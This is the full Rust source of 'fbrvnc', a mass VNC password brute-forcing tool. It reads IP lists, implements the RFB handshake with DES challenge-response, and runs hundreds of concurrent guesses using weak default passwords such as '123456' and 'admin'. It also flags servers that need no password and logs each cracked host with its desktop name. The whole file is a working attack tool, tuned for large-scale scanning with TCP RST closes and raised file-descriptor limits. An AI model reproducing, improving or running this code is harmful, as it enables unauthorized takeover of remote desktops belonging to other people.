use std::collections::{HashSet, VecDeque};
use std::fs::{File, OpenOptions};
use std::io::{self, BufRead, BufReader, Write};
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use des::cipher::generic_array::GenericArray;
use des::cipher::{BlockEncrypt, KeyInit};
use des::Des;
use futures::stream::{self, StreamExt};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::sync::Mutex as AsyncMutex;

// ============================================================================
// Constants
// ============================================================================

const VERSION: &str = "0x204";

const DEFAULT_IPS_FILE:     &str = "IPs.txt";
const DEFAULT_RESULTS_FILE: &str = "results.txt";
const DEFAULT_TIMEOUT:      f64  = 5.0;
const DEFAULT_THREADS:      usize = 500;
const DEFAULT_PORT:         u16  = 5900;

const DEFAULT_PASSWORDS: &[&str] = &["123456", "1234", "abc", "admin"];

const DASH_W: i16 = 55;
const DASH_H: i16 = 30;
const RECENT_HITS_LIMIT: usize = 12;
const PARTIAL_TICK_MS:   u64   = 300;
const FULL_TICK_SECS:    u64   = 6;

// ============================================================================
// Console abstraction
// ============================================================================

#[cfg(windows)]
mod con {
    use std::ffi::c_void;

    #[repr(C)] #[derive(Clone, Copy)] struct Coord { x: i16, y: i16 }
    #[repr(C)] #[derive(Clone, Copy)] struct SmallRect { left: i16, top: i16, right: i16, bottom: i16 }
    #[repr(C)] #[derive(Clone, Copy)]
    struct ConsoleScreenBufferInfo {
        size: Coord, cursor: Coord, attributes: u16, window: SmallRect, max_window_size: Coord,
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn GetStdHandle(n: u32) -> *mut c_void;
        fn SetConsoleCursorPosition(h: *mut c_void, p: Coord) -> i32;
        fn SetConsoleScreenBufferSize(h: *mut c_void, s: Coord) -> i32;
        fn SetConsoleWindowInfo(h: *mut c_void, a: i32, r: *const SmallRect) -> i32;
        fn GetConsoleScreenBufferInfo(h: *mut c_void, i: *mut ConsoleScreenBufferInfo) -> i32;
        fn FillConsoleOutputCharacterA(h: *mut c_void, c: i8, n: u32, p: Coord, w: *mut u32) -> i32;
        fn SetConsoleTitleA(t: *const i8) -> i32;
    }

    const STD_OUTPUT_HANDLE: u32 = 0xFFFF_FFF5;

    pub fn clear() {
        unsafe {
            let h = GetStdHandle(STD_OUTPUT_HANDLE);
            let mut info: ConsoleScreenBufferInfo = std::mem::zeroed();
            if GetConsoleScreenBufferInfo(h, &mut info) == 0 { return; }
            let cells = (info.size.x.max(0) as u32) * (info.size.y.max(0) as u32);
            let mut written = 0u32;
            FillConsoleOutputCharacterA(h, b' ' as i8, cells, Coord { x: 0, y: 0 }, &mut written);
            SetConsoleCursorPosition(h, Coord { x: 0, y: 0 });
        }
    }
    pub fn home() {
        unsafe { SetConsoleCursorPosition(GetStdHandle(STD_OUTPUT_HANDLE), Coord { x: 0, y: 0 }); }
    }
    pub fn resize(w: i16, h: i16) {
        unsafe {
            let hd = GetStdHandle(STD_OUTPUT_HANDLE);
            let mut info: ConsoleScreenBufferInfo = std::mem::zeroed();
            if GetConsoleScreenBufferInfo(hd, &mut info) == 0 { return; }
            let cur_w = info.window.right - info.window.left + 1;
            let cur_h = info.window.bottom - info.window.top + 1;
            if w < cur_w || h < cur_h {
                let tiny = SmallRect { left: 0, top: 0, right: 0, bottom: 0 };
                if SetConsoleWindowInfo(hd, 1, &tiny) == 0 { return; }
            }
            if SetConsoleScreenBufferSize(hd, Coord { x: w, y: h }) == 0 { return; }
            let full = SmallRect { left: 0, top: 0, right: w - 1, bottom: h - 1 };
            SetConsoleWindowInfo(hd, 1, &full);
        }
    }
    pub fn set_title(t: &str) {
        if let Ok(c) = std::ffi::CString::new(t) { unsafe { SetConsoleTitleA(c.as_ptr()); } }
    }
}

#[cfg(not(windows))]
mod con {
    use std::io::{self, Write};
    pub fn clear() { print!("\x1B[2J\x1B[H"); io::stdout().flush().ok(); }
    pub fn home() { print!("\x1B[H"); }
    pub fn resize(_w: i16, _h: i16) {}
    pub fn set_title(_t: &str) {}
}

// ============================================================================
// FIX #1: RST on drop (SO_LINGER = {1, 0})
// ============================================================================

#[cfg(unix)]
fn set_linger_rst_fd(fd: i32) {
    let l = libc::linger { l_onoff: 1, l_linger: 0 };
    unsafe {
        libc::setsockopt(
            fd,
            libc::SOL_SOCKET,
            libc::SO_LINGER,
            &l as *const _ as *const libc::c_void,
            std::mem::size_of::<libc::linger>() as libc::socklen_t,
        );
    }
}

#[cfg(windows)]
fn set_linger_rst_sock(sock: usize) {
    #[repr(C)] struct Linger { l_onoff: u16, l_linger: u16 }
    #[link(name = "ws2_32")]
    extern "system" {
        fn setsockopt(s: usize, level: i32, name: i32, val: *const u8, len: i32) -> i32;
    }
    const SOL_SOCKET: i32 = 0xffff;
    const SO_LINGER: i32  = 0x0080;
    let l = Linger { l_onoff: 1, l_linger: 0 };
    unsafe {
        setsockopt(sock, SOL_SOCKET, SO_LINGER, &l as *const _ as *const u8, 4);
    }
}

/// Guard: khi drop sẽ đặt SO_LINGER={1,0} → socket kế tiếp drop sẽ gửi RST.
/// Do thứ tự drop LIFO của Rust, `_rst` drop trước `TcpStream`, nên option
/// được áp trước khi kernel đóng socket.
struct RstGuard {
    #[cfg(unix)]    fd: i32,
    #[cfg(windows)] sock: usize,
}

impl RstGuard {
    fn new(s: &TcpStream) -> Self {
        #[cfg(unix)]
        { use std::os::unix::io::AsRawFd;    Self { fd: s.as_raw_fd() } }
        #[cfg(windows)]
        { use std::os::windows::io::AsRawSocket; Self { sock: s.as_raw_socket() as usize } }
    }
}

impl Drop for RstGuard {
    fn drop(&mut self) {
        #[cfg(unix)]    set_linger_rst_fd(self.fd);
        #[cfg(windows)] set_linger_rst_sock(self.sock);
    }
}

// ============================================================================
// FIX #6: raise RLIMIT_NOFILE on Unix
// ============================================================================

#[cfg(unix)]
fn raise_fd_limit(target: usize) {
    unsafe {
        let mut rl: libc::rlimit = std::mem::zeroed();
        if libc::getrlimit(libc::RLIMIT_NOFILE, &mut rl) != 0 { return; }
        if rl.rlim_cur >= target as u64 { return; }
        rl.rlim_cur = (target as u64).min(rl.rlim_max);
        libc::setrlimit(libc::RLIMIT_NOFILE, &rl);
    }
}

#[cfg(not(unix))]
fn raise_fd_limit(_target: usize) {}

// ============================================================================
// CLI
// ============================================================================

struct Cli {
    ips_file:       PathBuf,
    passwords_file: Option<PathBuf>,
    timeout:        f64,
    threads:        usize,
}

impl Cli {
    fn parse() -> Result<Self, String> {
        let mut cli = Cli {
            ips_file:       PathBuf::from(DEFAULT_IPS_FILE),
            passwords_file: None,
            timeout:        DEFAULT_TIMEOUT,
            threads:        DEFAULT_THREADS,
        };
        let mut it = std::env::args().skip(1);
        while let Some(arg) = it.next() {
            match arg.as_str() {
                "-i" | "--ip" => {
                    let v = it.next().ok_or("missing value for -i/--ip")?;
                    cli.ips_file = PathBuf::from(v);
                }
                "-p" | "--password" => {
                    let v = it.next().ok_or("missing value for -p/--password")?;
                    cli.passwords_file = Some(PathBuf::from(v));
                }
                "-t" | "--timeout" => {
                    let v = it.next().ok_or("missing value for -t/--timeout")?;
                    cli.timeout = v.parse::<f64>()
                        .map_err(|_| format!("invalid timeout: {}", v))?;
                    if cli.timeout <= 0.0 { return Err("timeout must be > 0".into()); }
                }
                "-th" | "--threads" => {
                    let v = it.next().ok_or("missing value for -th/--threads")?;
                    cli.threads = v.parse::<usize>()
                        .map_err(|_| format!("invalid threads: {}", v))?;
                    if cli.threads == 0 { return Err("threads must be > 0".into()); }
                }
                "-h" | "--help" => { print_usage(); std::process::exit(0); }
                other => return Err(format!("unknown argument: {}", other)),
            }
        }
        Ok(cli)
    }
}

fn print_usage() {
    println!("fbrvnc {} - VNC Brute (RST + flat queue)", VERSION);
    println!();
    println!("Usage: fbrvnc [options]");
    println!();
    println!("Options:");
    println!("  -i,  --ip <file>        IP list file          (default: {})", DEFAULT_IPS_FILE);
    println!("  -p,  --password <file>  Password list file    (default: built-in)");
    println!("  -t,  --timeout <sec>    Per-attempt timeout   (default: {})", DEFAULT_TIMEOUT);
    println!("  -th, --threads <n>      Concurrent workers    (default: {})", DEFAULT_THREADS);
    println!("  -h,  --help             Show this help");
    println!();
    println!("Notes:");
    println!("  - For 10k+ concurrency, raise ulimit:  ulimit -n 200000");
    println!("  - Passwords are deduped by their first 8 chars (VNC truncation).");
    println!("  - Failed attempts close with TCP RST (SO_LINGER=0) to avoid TIME_WAIT.");
    println!();
    println!("IP file format (one per line):");
    println!("    <ip>            use default port {}", DEFAULT_PORT);
    println!("    <ip>:<port>     explicit port (port 0 -> default {})", DEFAULT_PORT);
    println!("  Lines starting with '#' are ignored.");
}

// ============================================================================
// Loading
// ============================================================================

// FIX #7: derive Hash for HashSet<Server>
#[derive(Clone, PartialEq, Eq, Hash, Debug)]
struct Server { ip: String, port: u16 }

fn is_ip(s: &str) -> bool {
    let parts: Vec<&str> = s.split('.').collect();
    if parts.len() != 4 { return false; }
    parts.iter().all(|p| {
        !p.is_empty() && p.parse::<u16>().map(|n| n <= 255).unwrap_or(false)
    })
}

fn load_servers(path: &Path, default_port: u16) -> io::Result<Vec<Server>> {
    let file = File::open(path)
        .map_err(|e| io::Error::new(e.kind(), format!("\"{}\": {}", path.display(), e)))?;
    let mut out = Vec::new();
    for line in BufReader::new(file).lines().flatten() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') { continue; }

        if line.matches(':').count() == 1 {
            let parts: Vec<&str> = line.split(':').collect();
            if parts.len() == 2 && is_ip(parts[0]) {
                if let Ok(port) = parts[1].parse::<u16>() {
                    let port = if port == 0 { default_port } else { port };
                    out.push(Server { ip: parts[0].into(), port });
                }
            }
        } else if is_ip(line) {
            out.push(Server { ip: line.into(), port: default_port });
        }
    }
    Ok(out)
}

fn load_passwords(path: &Path) -> io::Result<Vec<String>> {
    let file = File::open(path)
        .map_err(|e| io::Error::new(e.kind(), format!("\"{}\": {}", path.display(), e)))?;
    Ok(BufReader::new(file).lines().flatten().collect())
}

fn default_passwords() -> Vec<String> {
    DEFAULT_PASSWORDS.iter().map(|s| s.to_string()).collect()
}

// ============================================================================
// DES (VNC legacy auth)
// ============================================================================

fn make_cipher(password: &str) -> Des {
    let pb = password.as_bytes();
    let mut key = [0u8; 8];
    for (i, k) in key.iter_mut().enumerate() {
        let b = if i < pb.len() { pb[i] } else { 0 };
        *k = b.reverse_bits();
    }
    Des::new(&GenericArray::from(key))
}

// ============================================================================
// FIX #2: RFB auth with version echo + RST on all failure paths
// ============================================================================

struct RfbResult { null: bool, name: String }

async fn rfb_attempt(
    host: &str, port: u16, cipher: &Des, timeout: Duration,
) -> Option<RfbResult> {
    let sa = format!("{}:{}", host, port).parse::<SocketAddr>().ok()?;
    let mut s = tokio::time::timeout(timeout, TcpStream::connect(sa)).await.ok()?.ok()?;
    s.set_nodelay(true).ok();

    // FIX #1: guarantee RST on drop (any `return None` OR success)
    let _rst = RstGuard::new(&s);

    // --- ProtocolVersion ---
    let mut ver = [0u8; 12];
    tokio::time::timeout(timeout, s.read_exact(&mut ver)).await.ok()?.ok()?;
    if &ver[..3] != b"RFB" { return None; }

    // Parse "RFB XXX.YYY\n"
    let major: u32 = std::str::from_utf8(&ver[4..7]).ok()?.parse().ok()?;
    let minor: u32 = std::str::from_utf8(&ver[8..11]).ok()?.parse().ok()?;
    if major != 3 || minor < 3 { return None; }

    // Echo the exact 12 bytes the server sent (spec-compliant)
    s.write_all(&ver).await.ok()?;

    // --- Security Handshake ---
    let method: u32 = if minor >= 7 {
        // RFB 3.7+: count + list of types
        let mut count = [0u8; 1];
        tokio::time::timeout(timeout, s.read_exact(&mut count)).await.ok()?.ok()?;
        if count[0] == 0 { return None; }  // server refused
        let mut types = vec![0u8; count[0] as usize];
        tokio::time::timeout(timeout, s.read_exact(&mut types)).await.ok()?.ok()?;
        if types.contains(&2)      { 2 }
        else if types.contains(&1) { 1 }
        else                       { return None; }
    } else {
        // RFB 3.3: 4-byte security type
        let mut m = [0u8; 4];
        tokio::time::timeout(timeout, s.read_exact(&mut m)).await.ok()?.ok()?;
        u32::from_be_bytes(m)
    };

    // --- Method handling ---
    let (null, name) = match method {
        1 => {
            // None auth (no password needed)
            if minor >= 7 {
                s.write_all(&[1]).await.ok()?;   // selection
            }
            s.write_all(&[1]).await.ok()?;       // ClientInit (shared=1)
            (true, read_server_name(&mut s, timeout).await?)
        }
        2 => {
            // VNC Auth (DES challenge-response)
            if minor >= 7 {
                s.write_all(&[2]).await.ok()?;   // selection
            }
            let mut ch = [0u8; 16];
            tokio::time::timeout(timeout, s.read_exact(&mut ch)).await.ok()?.ok()?;

            let mut b1 = GenericArray::clone_from_slice(&ch[..8]);
            let mut b2 = GenericArray::clone_from_slice(&ch[8..]);
            cipher.encrypt_block(&mut b1);
            cipher.encrypt_block(&mut b2);

            let mut resp = [0u8; 16];
            resp[..8].copy_from_slice(&b1);
            resp[8..].copy_from_slice(&b2);
            s.write_all(&resp).await.ok()?;

            let mut st = [0u8; 4];
            tokio::time::timeout(timeout, s.read_exact(&mut st)).await.ok()?.ok()?;
            if u32::from_be_bytes(st) != 0 {
                // FAIL: _rst drops → RST. No TIME_WAIT.
                return None;
            }

            s.write_all(&[1]).await.ok()?;       // ClientInit (shared=1)
            (false, read_server_name(&mut s, timeout).await?)
        }
        _ => return None,  // unsupported security type → RST
    };

    Some(RfbResult { null, name })
    // success: _rst drops → RST too (fine, we already got the name)
}

async fn read_server_name(s: &mut TcpStream, timeout: Duration) -> Option<String> {
    let mut h = [0u8; 24];
    tokio::time::timeout(timeout, s.read_exact(&mut h)).await.ok()?.ok()?;
    let namelen = u32::from_be_bytes([h[20], h[21], h[22], h[23]]) as usize;
    if namelen == 0    { return Some(String::new()); }
    if namelen > 4096  { return Some("<name too long>".into()); }
    let mut name = vec![0u8; namelen];
    tokio::time::timeout(timeout, s.read_exact(&mut name)).await.ok()?.ok()?;
    Some(String::from_utf8_lossy(&name).into_owned())
}

// ============================================================================
// Result writer
// ============================================================================

struct ResultWriter { file: Mutex<File> }

impl ResultWriter {
    fn open(path: &Path) -> io::Result<Self> {
        let file = OpenOptions::new()
            .create(true).write(true).truncate(true).open(path)?;
        Ok(Self { file: Mutex::new(file) })
    }
    fn write_line(&self, line: &str) {
        let mut f = match self.file.lock() {
            Ok(g)  => g,
            Err(_) => { eprintln!("[!] result writer lock poisoned"); return; }
        };
        if let Err(e) = f.write_all(format!("{}\n", line).as_bytes()) {
            eprintln!("[!] write error: {}", e);
        }
    }
}

// ============================================================================
// Config + Dashboard state
// ============================================================================

#[derive(Clone)]
struct Config {
    threads:      usize,
    timeout:      f64,
    results_file: String,
}

// FIX #8: removed current_pw, password_idx (no longer meaningful in flat queue)
#[derive(Clone)]
struct StateInner {
    total_servers:     usize,
    remaining_servers: usize,
    password_count:    usize,
    attempts:          u64,
    start:             Instant,
    finish_time:       Option<Duration>,
    results:           VecDeque<String>,
    finished:          bool,
}

impl StateInner {
    fn new() -> Self {
        Self {
            total_servers: 0, remaining_servers: 0, password_count: 0,
            attempts: 0, start: Instant::now(), finish_time: None,
            results: VecDeque::with_capacity(RECENT_HITS_LIMIT), finished: false,
        }
    }
    fn elapsed(&self) -> Duration {
        self.finish_time.unwrap_or_else(|| self.start.elapsed())
    }
    fn cracked(&self) -> u64 {
        self.total_servers.saturating_sub(self.remaining_servers) as u64
    }
}

struct SharedState { inner: Mutex<StateInner> }
impl SharedState { fn new() -> Self { Self { inner: Mutex::new(StateInner::new()) } } }

fn fmt_duration(secs: u64) -> String {
    format!("{:02}:{:02}:{:02}", secs / 3600, (secs % 3600) / 60, secs % 60)
}

fn pad_to(s: &str, w: usize) -> String {
    let n = s.chars().count();
    if n >= w { s.chars().take(w).collect() }
    else {
        let mut r = String::with_capacity(w);
        r.push_str(s);
        r.push_str(&" ".repeat(w - n));
        r
    }
}

fn two_col(a: &str, b: &str) -> String {
    let w = DASH_W as usize;
    let a_len = a.chars().count();
    let b_len = b.chars().count();
    let gap = w.saturating_sub(1 + a_len + b_len).max(1);
    format!(" {}{}{}", a, " ".repeat(gap), b)
}

fn dashboard_lines(s: &StateInner, cfg: &Config) -> Vec<String> {
    let w = DASH_W as usize;
    let elapsed = s.elapsed();
    let secs    = elapsed.as_secs();
    let speed   = if elapsed.as_secs_f64() > 0.0 {
        s.attempts as f64 / elapsed.as_secs_f64()
    } else { 0.0 };

    let total_est = (s.total_servers as u64).saturating_mul(s.password_count as u64);
    let progress_pct = if s.finished {
        100.0
    } else if total_est > 0 {
        ((s.attempts as f64 / total_est as f64) * 100.0).min(99.99)
    } else { 0.0 };

    let eta_attempts = total_est.saturating_sub(s.attempts);
    let eta_secs = if speed > 0.0 { (eta_attempts as f64 / speed) as u64 } else { 0 };

    let bar_w  = 24usize;
    let filled = ((progress_pct / 100.0) * bar_w as f64).round() as usize;
    let bar = format!(
        "{}{}",
        "=".repeat(filled.min(bar_w)),
        " ".repeat(bar_w.saturating_sub(filled))
    );

    let sep  = "=".repeat(w);
    let dash = "-".repeat(w);

    let l_att   = format!("Attempts  : {}", s.attempts);
    let r_speed = format!("Speed     : {:.1}/s", speed);
    let l_el    = format!("Elapsed   : {}", fmt_duration(secs));
    let r_eta   = format!("ETA       : {}", fmt_duration(eta_secs));
    let l_th    = format!("Threads   : {}", cfg.threads);
    let r_to    = format!("Timeout   : {:.1}s", cfg.timeout);
    let l_res   = format!("Results   : {}", cfg.results_file);

    let mut v = Vec::with_capacity(12);
    v.push(sep.clone());
    v.push(pad_to(&format!(" fbrvnc {} - VNC Brute", VERSION), w));
    v.push(sep);
    v.push(pad_to(&format!(" Status     : {}",
        if s.finished { "FINISHED" } else { "RUNNING" }), w));
    v.push(pad_to(&format!(" Servers    : {} total, {} cracked, {} remaining",
        s.total_servers, s.cracked(), s.remaining_servers), w));
    v.push(pad_to(&format!(" Passwords  : {} unique (deduped by 8-char prefix)",
        s.password_count), w));
    v.push(pad_to(&format!(" Progress   : [{}] {:.2}%", bar, progress_pct), w));
    v.push(pad_to(&two_col(&l_att, &r_speed), w));
    v.push(pad_to(&two_col(&l_el,  &r_eta),   w));
    v.push(pad_to(&two_col(&l_th,  &r_to),    w));
    v.push(pad_to(&l_res, w));
    v.push(dash);
    v
}

fn hits_lines(s: &StateInner) -> Vec<String> {
    let w = DASH_W as usize;
    let mut v = Vec::with_capacity(RECENT_HITS_LIMIT + 1);
    let mut shown = 0usize;
    for line in s.results.iter().take(RECENT_HITS_LIMIT) {
        v.push(pad_to(&format!(" {}", line), w));
        shown += 1;
    }
    for _ in shown..RECENT_HITS_LIMIT { v.push(pad_to("", w)); }
    v.push("=".repeat(w));
    v
}

fn emit_lines(lines: &[String]) {
    let stdout = io::stdout();
    let mut lock = stdout.lock();
    for l in lines {
        lock.write_all(l.as_bytes()).ok();
        lock.write_all(b"\r\n").ok();
    }
    lock.flush().ok();
}

fn render_full(s: &StateInner, cfg: &Config) {
    con::clear();
    let mut all = dashboard_lines(s, cfg);
    all.extend(hits_lines(s));
    emit_lines(&all);
}

fn render_partial(s: &StateInner, cfg: &Config) {
    con::home();
    let mut all = dashboard_lines(s, cfg);
    all.extend(hits_lines(s));
    emit_lines(&all);
}

async fn render_loop(
    shared:   Arc<SharedState>,
    cfg:      Arc<Config>,
    shutdown: Arc<AtomicBool>,
) {
    {
        let st = shared.inner.lock().unwrap().clone();
        render_full(&st, &cfg);
    }
    let mut last_full = Instant::now();

    let mut tick = tokio::time::interval(Duration::from_millis(PARTIAL_TICK_MS));
    tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    tick.tick().await;

    loop {
        tick.tick().await;

        let is_shutdown = shutdown.load(Ordering::Relaxed);
        let st = shared.inner.lock().unwrap().clone();

        let need_full = is_shutdown
            || last_full.elapsed() >= Duration::from_secs(FULL_TICK_SECS);

        if need_full {
            render_full(&st, &cfg);
            last_full = Instant::now();
        } else {
            render_partial(&st, &cfg);
        }

        if is_shutdown { break; }
    }
}

// ============================================================================
// FIX #3 + #4 + #5: flat queue + cracked set + password dedup
// ============================================================================

async fn run_brute(
    servers:   Vec<Server>,
    passwords: Vec<String>,
    writer:    Arc<ResultWriter>,
    shared:    Arc<SharedState>,
    cfg:       Arc<Config>,
) -> io::Result<()> {
    let total_servers = servers.len();
    let timeout       = Duration::from_secs_f64(cfg.timeout);
    let workers       = cfg.threads.max(1);

    // FIX #5: dedup passwords by their 8-char prefix (VNC truncation)
    let mut seen = HashSet::<String>::new();
    let passwords: Vec<String> = passwords.into_iter()
        .filter(|pw| {
            let key: String = pw.chars().take(8).collect();
            seen.insert(key)
        })
        .collect();
    let password_count = passwords.len();

    // Pre-compute DES cipher + Arc<str> per password.
    // (In flat-queue design, each password is used across many servers,
    //  so precomputing avoids rebuilding DES key schedules repeatedly.)
    let entries: Arc<Vec<(Arc<str>, Arc<Des>)>> = Arc::new(
        passwords.into_iter()
            .map(|pw| {
                let cipher = Arc::new(make_cipher(&pw));
                (Arc::from(pw), cipher)
            })
            .collect()
    );

    {
        let mut s = shared.inner.lock().unwrap();
        s.total_servers     = total_servers;
        s.remaining_servers = total_servers;
        s.password_count    = password_count;
        s.start             = Instant::now();
    }

    // FIX #4: shared cracked-server set (skip already-cracked servers)
    let cracked: Arc<AsyncMutex<HashSet<Server>>> = Arc::new(AsyncMutex::new(HashSet::new()));

    let shutdown      = Arc::new(AtomicBool::new(false));
    let render_handle = tokio::spawn(render_loop(shared.clone(), cfg.clone(), shutdown.clone()));

    let servers_arc = Arc::new(servers);

    // FIX #3: lazy flat queue over (server_idx, pw_idx).
    // `stream::iter` + `flat_map` yields items on demand → memory is O(workers),
    // not O(servers × passwords). No head-of-line blocking by password.
    let queue = stream::iter(0..servers_arc.len())
        .flat_map(|srv_idx| {
            let entries = entries.clone();
            stream::iter((0..entries.len()).map(move |pw_idx| (srv_idx, pw_idx)))
        });

    queue.for_each_concurrent(workers, |(srv_idx, pw_idx)| {
        let servers = servers_arc.clone();
        let entries = entries.clone();
        let cracked = cracked.clone();
        let writer  = writer.clone();
        let shared  = shared.clone();

        async move {
            let srv = &servers[srv_idx];

            // Fast skip: already cracked (race-safe check, cheap)
            {
                let c = cracked.lock().await;
                if c.contains(srv) { return; }
            }

            let (pw, cipher) = entries[pw_idx].clone();  // Arc clones, cheap

            let res = rfb_attempt(&srv.ip, srv.port, &cipher, timeout).await;

            {
                let mut s = shared.inner.lock().unwrap();
                s.attempts = s.attempts.wrapping_add(1);
            }

            if let Some(res) = res {
                let pw_str = if res.null {
                    "null".to_string()
                } else {
                    pw.as_ref().to_string()
                };
                let line = format!("{}:{}-{}-[{}]", srv.ip, srv.port, pw_str, res.name);
                writer.write_line(&line);

                // Only the FIRST worker to crack this server updates counters
                let newly = {
                    let mut c = cracked.lock().await;
                    c.insert(srv.clone())
                };
                if newly {
                    let mut s = shared.inner.lock().unwrap();
                    s.remaining_servers = s.remaining_servers.saturating_sub(1);
                    s.results.push_back(line);
                    while s.results.len() > RECENT_HITS_LIMIT {
                        s.results.pop_front();
                    }
                }
            }
        }
    }).await;

    {
        let mut s = shared.inner.lock().unwrap();
        s.finished = true;
        s.finish_time = Some(s.start.elapsed());
    }
    shutdown.store(true, Ordering::Relaxed);
    render_handle.await.ok();

    Ok(())
}

// ============================================================================
// Entry point
// ============================================================================

fn main() {
    let cli = match Cli::parse() {
        Ok(c)  => c,
        Err(e) => {
            eprintln!("error: {}", e);
            eprintln!();
            print_usage();
            std::process::exit(1);
        }
    };

    // FIX #6: bump FD limit early (Unix)
    raise_fd_limit(cli.threads * 2 + 100);

    let servers = match load_servers(&cli.ips_file, DEFAULT_PORT) {
        Ok(s)  => s,
        Err(e) => { eprintln!("error: cannot load servers: {}", e); std::process::exit(1); }
    };
    if servers.is_empty() {
        eprintln!("error: no servers loaded from \"{}\"", cli.ips_file.display());
        std::process::exit(1);
    }

    let (passwords, _pw_source) = match &cli.passwords_file {
        Some(p) => {
            let list = match load_passwords(p) {
                Ok(v)  => v,
                Err(e) => { eprintln!("error: cannot load password file: {}", e); std::process::exit(1); }
            };
            if list.is_empty() {
                eprintln!("error: password file \"{}\" is empty", p.display());
                std::process::exit(1);
            }
            (list, p.display().to_string())
        }
        None => (default_passwords(), "built-in default".to_string()),
    };

    con::set_title(&format!("fbrvnc {} - VNC Brute", VERSION));
    con::resize(DASH_W, DASH_H);

    let writer = match ResultWriter::open(Path::new(DEFAULT_RESULTS_FILE)) {
        Ok(w)  => Arc::new(w),
        Err(e) => {
            eprintln!("error: cannot open \"{}\": {}", DEFAULT_RESULTS_FILE, e);
            std::process::exit(1);
        }
    };

    let shared = Arc::new(SharedState::new());
    let cfg    = Arc::new(Config {
        threads:      cli.threads,
        timeout:      cli.timeout,
        results_file: DEFAULT_RESULTS_FILE.to_string(),
    });

    let rt = tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .build()
        .expect("failed to create tokio runtime");

    if let Err(e) = rt.block_on(run_brute(
        servers, passwords, writer, shared, cfg,
    )) {
        eprintln!("[!] error: {}", e);
        std::process::exit(1);
    }

    println!();
    println!("Press Enter to exit...");
    let mut _buf = String::new();
    io::stdin().read_line(&mut _buf).ok();
}
